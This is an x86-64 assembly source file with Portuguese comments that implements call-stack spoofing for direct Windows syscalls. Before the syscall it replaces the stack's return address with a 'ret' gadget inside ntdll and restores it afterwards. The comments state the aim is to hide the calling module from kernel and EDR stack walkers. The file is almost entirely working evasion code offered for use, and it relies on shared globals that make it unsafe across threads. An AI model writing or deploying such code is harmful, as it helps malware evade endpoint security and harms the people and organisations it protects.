# language: GAS assembly (Intel syntax), file: sys_spoof.S
#
# Spoofing de call stack para o syscall direto.
#
# O que o kernel e o EDR veem: no momento do "syscall", o return address gravado
# na pilha e o endereco do stub no NOSSO modulo. Stack walker acha isso rapido.
#
# Aqui o return address e trocado, no proprio slot da pilha, por um gadget "ret"
# dentro da ntdll, e restaurado logo depois do syscall. A pilha NAO cresce nem
# encolhe: os argumentos 5+ do syscall ficam exatamente onde o kernel espera
# (offsets a partir de RSP). Foi por isso que nao usei push/pop.
#
# Registradores: o kernel destroi RCX e R11 no syscall, entao o return address
# original e guardado em RBX (preservado) e o RBX do chamador fica num global,
# porque mexer na pilha desalinharia os argumentos.

.intel_syntax noprefix
.text

# globais preenchidos por spoof_prepare()
.globl spoof_g_ssn
.globl spoof_g_gadget
.globl spoof_g_rbx

.bss
.align 8
spoof_g_ssn:    .quad 0
spoof_g_gadget: .quad 0
spoof_g_rbx:    .quad 0

.text
.globl spoof_num
# long spoof_num(unsigned long ssn, unsigned long gadget, void* arg1)
#   rcx = ssn, rdx = gadget, r8 = arg1 (ponteiro de saida)
spoof_num:
    mov [rip + spoof_g_ssn], rcx
    mov [rip + spoof_g_gadget], rdx
    mov [rip + spoof_g_rbx], rbx        # guarda o RBX do chamador
    mov r9, r8                          # arg1 do syscall fica em r10 no kernel
    mov rbx, [rsp]                      # return address real
    mov rax, [rip + spoof_g_gadget]
    mov [rsp], rax                      # <- o unwinder passa a ver a ntdll
    mov rax, [rip + spoof_g_ssn]        # SSN
    mov r10, r9                         # arg1
    syscall
    mov [rsp], rbx                      # devolve o return address real
    mov rbx, [rip + spoof_g_rbx]        # devolve o RBX do chamador
    ret

# ABI: sem .cfi, funcao folha, nao usa stack frame proprio.